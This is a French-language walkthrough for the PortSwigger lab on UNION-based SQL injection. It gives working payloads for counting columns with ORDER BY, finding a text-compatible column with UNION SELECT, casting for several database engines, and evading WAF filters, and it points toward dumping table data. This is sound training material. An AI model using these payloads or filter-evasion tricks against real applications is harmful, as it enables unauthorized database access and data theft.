---
icon: database
---

# Attaque UNION — trouver la colonne compatible texte

### SQL injection UNION attack, finding a column containing text

{% embed url="https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text" %}

**Objectif :** insérer une ligne `UNION` contenant la _valeur-test_ (`PjNkGQ`) pour identifier quelle colonne accepte des chaînes, afin d’extraire ensuite des données textuelles.

#### 1) Confirmer le nombre de colonnes (si non déjà connu)

*   Tester avec `ORDER BY` incrémental :

    ```sql
    ' ORDER BY 1-- -
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```

    Quand `ORDER BY N` provoque une erreur, le nombre de colonnes est `< N`.

#### 2) Injecter une ligne `UNION` contenant la valeur fournie

*   Exemple pour **3 colonnes** :

    ```sql
    ' UNION SELECT NULL, 'PjNkGQ', NULL-- -
    ```

    — si la réponse affiche `PjNkGQ`, la **2ᵉ colonne** est compatible texte.

#### 3) Variantes pour localiser la colonne visible

*   Tester la constante dans chaque position :

    ```sql
    ' UNION SELECT 'PjNkGQ', NULL, NULL-- -
    ' UNION SELECT NULL, NULL, 'PjNkGQ'-- -
    ```
*   Utiliser constantes distinctes pour cartographier les colonnes visibles :

    ```sql
    ' UNION SELECT 'A','B','C'-- -
    ```

#### 4) Gérer les erreurs de types

* Si `UNION` échoue pour incompatibilité de type, utiliser `NULL` pour les colonnes non textuelles ou caster la constante selon le SGBD :
  *   **MySQL / PostgreSQL** :

      ```sql
      ' UNION SELECT NULL, CAST('PjNkGQ' AS CHAR), NULL-- -
      ```
  *   **MSSQL** :

      ```sql
      ' UNION SELECT NULL, CAST('PjNkGQ' AS VARCHAR(8000)), NULL-- -
      ```
  *   **Oracle** :

      ```sql
      ' UNION SELECT NULL, TO_CHAR('PjNkGQ'), NULL-- -
      ```
* Si certaines colonnes exigent des types numériques, laisser `NULL` pour celles-ci et placer le texte uniquement dans la colonne candidate.

#### 5) Si un WAF / filtrage bloque `UNION`

* Varier le commentaire / espacement : `-- -`, `--`, `/* ... */`.
* Construire la chaîne via fonctions (ex. `CONCAT('P','jNkGQ')`) pour contourner une normalisation stricte.

#### 6) Résultat attendu

* La réponse contient `PjNkGQ` → colonne texte identifiée. À partir de là, construire les `UNION SELECT` pour l’énumération (tables/colonnes/dumps).
